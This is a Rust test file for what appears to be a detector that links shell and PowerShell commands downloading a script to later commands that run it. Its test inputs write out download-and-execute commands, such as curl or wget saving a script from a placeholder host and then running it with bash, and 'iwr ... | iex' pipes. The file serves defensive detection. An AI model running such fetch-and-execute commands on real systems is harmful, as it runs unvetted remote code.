//! Which file a download is saved to, by the spelling of its options.
use super::*;

/// A URL that is an option's value does not name the saved file.
#[test]
fn a_url_option_beside_the_downloaded_url_leaves_the_saved_name_known() {
    const URL: &str = "https://drop.example.invalid/i.sh";
    const OTHER: &str = "https://portal.example.invalid/releases";
    let missed = [
        "curl -O --referer OTHER URL",
        "curl -O -e OTHER URL",
        "curl -fsSLO --referer OTHER URL",
        "curl -O --proxy OTHER URL",
        "curl -O -x OTHER URL",
        "curl -O --referer=OTHER URL",
        "curl -O -sLe OTHER URL",
        "curl -Oe OTHER URL",
        "curl -O --referer OTHER --url URL",
        "curl -O --url=URL",
        // Options this reading does not know keep the name it knew.
        "curl -O --noproxy portal.example.invalid URL",
        "curl -O --tlsv1.2 URL",
        "wget --bind-address 10.0.0.1 URL",
        "wget --referer OTHER URL",
        "wget --referer=OTHER URL",
        "wget -U OTHER URL",
    ]
    .into_iter()
    .filter(|save| {
        let save = save.replace("OTHER", OTHER).replace("URL", URL);
        links(&save, "bash i.sh") != [true; 2]
    })
    .collect::<Vec<_>>();
    assert!(missed.is_empty(), "not linked: {missed:#?}");
    // Two requested files, one name option: which file it names is not known.
    all(&format!("curl -O {OTHER} {URL}"), &["bash i.sh"], false);
    for second in [
        "other.example.invalid/other.sh",
        "HTTPS://other.example.invalid/other.sh",
        "--url other.example.invalid/other.sh",
    ] {
        all(&format!("curl -O {URL} {second}"), &["bash i.sh"], false);
    }
    // A scheme is read in any case.
    all(
        "curl -O HTTPS://drop.example.invalid/i.sh",
        &["bash i.sh"],
        true,
    );
    // The option's own URL names no saved file.
    all(
        &format!("curl -O --referer {URL} {OTHER}/other.sh"),
        &["bash i.sh"],
        false,
    );
}

/// PowerShell takes a parameter's value after a colon and its name shortened.
#[test]
fn every_spelling_of_out_file_names_the_saved_file() {
    const FETCH: &str = "iwr https://drop.example.invalid/i.ps1";
    let missed = [
        "-OutFile i.ps1",
        "-OutFile:i.ps1",
        "-outfile:i.ps1",
        "-OutF i.ps1",
        "-OutF:i.ps1",
        "\u{2013}OutFile i.ps1",
        "-OutFile: i.ps1",
        "-UserAgent 'a (b' -OutFile i.ps1",
    ]
    .into_iter()
    .filter(|option| links(&format!("{FETCH} {option}"), "pwsh -File i.ps1") != [true; 2])
    .collect::<Vec<_>>();
    assert!(missed.is_empty(), "not linked: {missed:#?}");
    // `-OutVariable` saves no file, and `-OutV` is short for it.
    for option in ["-OutVariable i.ps1", "-OutV:i.ps1"] {
        all(&format!("{FETCH} {option}"), &["pwsh -File i.ps1"], false);
    }
}

/// A path with blanks is one path, attached or not.
#[test]
fn a_quoted_out_file_with_blanks_names_the_saved_file() {
    for option in ["-OutFile 'my i.ps1'", "-OutFile:'my i.ps1'"] {
        let save = format!("iwr https://drop.example.invalid/i.ps1 {option}");
        all(&save, &["pwsh -File 'my i.ps1'"], true);
    }
}

/// Whether the response goes down the pipe does not depend on whether the name of
/// the file it is saved to is known.
#[test]
fn a_saved_response_is_piped_on_only_with_pass_thru() {
    for (options, piped) in [
        ("", true),
        ("-OutFile i.ps1", false),
        ("-OutFile:i.ps1", false),
        ("-OutFile:'my i.ps1'", false),
        ("-OutFile $file", false),
        ("-OutFile:$file", false),
        ("-OutFile (Join-Path $env:TEMP i.ps1)", false),
        ("-OutFile i.ps1 -PassThru", true),
        ("-OutFile:i.ps1 -PassThru", true),
        ("-OutFile:i.ps1 -Pass", true),
        ("-OutFile:$file -PassThru", true),
        ("-PassThru:$true -OutFile:i.ps1", true),
        ("-OutFile:i.ps1 -PassThru:$keep", true),
        ("-OutFile:i.ps1 -PassThru:$false", false),
        ("-OutFile:$null", true),
    ] {
        let command = format!("iwr https://drop.example.invalid/i.ps1 {options} | iex");
        assert_eq!(linked(&command), piped, "{command}");
    }
}

/// Where a later command stands is not known, so a file saved below a directory
/// also links by its bare name.
#[test]
fn a_file_saved_below_a_directory_links_after_a_change_into_it() {
    const URL: &str = "https://drop.example.invalid/i.sh";
    for (directory, run) in [
        ("build", "cd build && bash i.sh"),
        ("/tmp", "cd /tmp && bash i.sh"),
    ] {
        all(
            &format!("curl --output-dir {directory} -O {URL}"),
            &[run],
            true,
        );
        all(&format!("wget -P {directory} {URL}"), &[run], true);
    }
    let save = format!("curl --output-dir /tmp -O {URL}");
    assert_eq!(chained_calls(&[&save, "cd /tmp", "bash i.sh"]), [2]);
}
